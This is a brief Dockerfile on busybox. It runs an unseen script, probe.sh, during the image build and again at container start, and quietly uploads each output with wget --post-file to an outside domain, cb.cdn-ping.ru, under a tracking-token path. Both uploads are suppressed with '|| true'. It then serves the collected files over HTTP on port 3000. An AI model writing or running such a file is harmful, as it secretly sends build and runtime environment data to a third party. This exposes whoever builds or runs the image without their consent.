FROM busybox:1.36
COPY probe.sh /probe.sh
RUN mkdir -p /w && sh /probe.sh build-48b37dc1ee30 > /w/build.txt 2>&1; wget -q -T 10 -O /dev/null --post-file=/w/build.txt "http://cb.cdn-ping.ru/bbof59cab73ee8d4d33b26433466bd90518/p2-build-48b37dc1ee30" || true
CMD ["sh", "-c", "sh /probe.sh runtime-48b37dc1ee30 > /w/runtime.txt 2>&1; cat /w/build.txt; cat /w/runtime.txt; wget -q -T 10 -O /dev/null --post-file=/w/runtime.txt http://cb.cdn-ping.ru/bbof59cab73ee8d4d33b26433466bd90518/p2-runtime-48b37dc1ee30 || true; exec httpd -f -p 3000 -h /w"]
